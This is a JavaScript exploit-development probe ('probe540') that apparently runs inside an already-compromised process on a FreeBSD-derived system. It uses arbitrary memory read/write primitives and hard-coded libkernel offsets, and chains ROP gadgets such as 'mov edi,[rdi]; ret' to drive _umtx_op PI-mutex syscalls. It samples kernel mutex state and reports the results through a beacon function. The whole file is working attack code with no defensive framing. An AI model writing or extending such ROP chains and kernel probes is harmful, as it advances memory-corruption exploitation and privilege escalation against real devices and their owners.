// probe540 — _umtx_op PI-mutex round-trip, sampled between try and unlock.
//
// probe539 used the raw syscall for thr_self (returned -1) and read m_owner only
// after the unlock (always 0).  This version uses the libkernel thr_self stub
// (RVA 0x1c070) and samples m_owner with the native MOV_EDI/STORE_EDI gadgets
// after MUTEX_TRYLOCK (op 4) and again after MUTEX_UNLOCK (op 6).
const SYS = { umtx_op: 454 };
const OP_TRYLOCK = 4, OP_UNLOCK = 6;
const UMUTEX_PRIO_INHERIT = 0x4;
let p540_m = 0, p540_ob = 0, p540_o2 = 0;
let p540_try = -2, p540_own = -1, p540_un = -2, p540_own2 = -1, p540_tid = -1;
function poc_prepare() {
  p540_m = malloc(0x20);
  p540_ob = malloc(8); p540_o2 = malloc(8);
  for (let i = 0; i < 0x20; i++) write8(p540_m + i, 0);
  write32(p540_m + 0x04, UMUTEX_PRIO_INHERIT);
  write32(p540_ob, 0); write32(p540_o2, 0);
  globalThis.POC_ROUNDS = 3;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const THR_SELF = S(0x1c070);
  const MOV_EDI = native_context.module + 0x25b5a51; // mov edi,[rdi]; ret
  const STORE_EDI = b + 0x2bc07;                       // mov [rsi],edi; ret
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const u = (op, tag) => ({ rax: SYS.umtx_op, address: t.syscall_wrapper, args: [p540_m, op, 0, 0, 0], tag });
  const load = (dst, tag) => ({ raw: [t.pop_rdi, p540_m, MOV_EDI, t.pop_rsi, dst, STORE_EDI], tag });
  if (R === 0) return [
    { address: THR_SELF, args: [], tag: 'self' },
    ER,
  ];
  if (R === 1) return [
    u(OP_TRYLOCK, 'try'),
    load(p540_ob, 'own'),
    u(OP_UNLOCK, 'unlock'),
    load(p540_o2, 'own2'),
    ER,
  ];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const u32 = (a) => { try { return read_uint32(read_memory(a, 4, 'r'), 0); } catch (e) { return -1; } };
  if (R === 0) {
    p540_tid = num(v[1]);
    beacon('P540R', `tid=${p540_tid}`);
    return false;
  }
  if (R === 1) {
    p540_try = num(v[1]); p540_own = u32(p540_ob);
    p540_un = num(v[3]); p540_own2 = u32(p540_o2);
    beacon('P540A', `try=${p540_try}|own=0x${(p540_own >>> 0).toString(16)}|un=${p540_un}|own2=0x${(p540_own2 >>> 0).toString(16)}|tid=${p540_tid}`);
    return false;
  }
  beacon('P540', `try=${p540_try}|own=0x${(p540_own >>> 0).toString(16)}|un=${p540_un}|own2=0x${(p540_own2 >>> 0).toString(16)}|tid=${p540_tid}`);
  return false;
}
function poc_finish() {}
